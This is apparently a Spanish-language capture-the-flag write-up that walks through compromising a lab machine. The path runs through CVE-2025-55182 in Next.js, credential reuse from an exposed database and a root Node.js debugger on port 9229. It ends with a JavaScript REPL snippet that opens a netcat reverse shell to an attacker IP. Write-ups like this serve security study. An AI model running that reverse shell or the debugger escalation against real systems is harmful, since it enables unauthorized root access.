**Dificultad**: Easy

**Vulnerabilidad**:
* React2Shell (CVE-2025-55182)
Vulnerabilidad de deserialización insegura en el backend de React que permite la ejecución remota de código al procesar peticiones HTTP con payloads maliciosos sin validación adecuada.

**Versiones afectadas**:

* React (19.0, 19.1.0, 19.1.1 y 19.2.0): react-server-dom-webpack, react-server-dom-turbopack, react-server-dom-parcel.

* Next.js: Todas las ramas 15.x y 16.x previas a los parches de seguridad, así como versiones desde 14.3.0-canary.77 en adelante.

**Fases del pentest**:

1. Intrusión
La aplicación web ejecutaba Next.js 15.0.3, vulnerable a CVE-2025-55182 (React2Shell). Mediante su explotación se obtuvo una shell inicial como el usuario www-data. Durante la enumeración del sistema se identificaron dos usuarios con shell (root y engineer) y el archivo de base de datos /opt/reactor-app/reactor.db.

2. Movimiento lateral
Al inspeccionar la base de datos expuesta (reactor.db), se extrajeron las credenciales del usuario engineer. Debido a la reutilización de contraseñas entre la aplicación y el sistema operativo, fue posible autenticarse vía SSH como engineer.

3. Escalada de Privilegios
Durante la enumeración interna se detectó un servicio de Node.js escuchando localmente en 127.0.0.1:9229 con el modo de depuración habilitado bajo el usuario root:
Bash

root /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js

Para interactuar con el depurador expuesto únicamente en localhost, se configuró un túnel mediante SSH Local Port Forwarding y se estableció conexión utilizando node inspect <ip>:<puerto>.

Dentro del entorno de depuración (repl), se ejecutó el siguiente código para invocar una reverse shell con privilegios de root:

```javascript
repl
require = process.mainModule.require
require('child_process').execSync('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.164 4444 >/tmp/f')
```
Con esto se obtuvo acceso completo al sistema como root.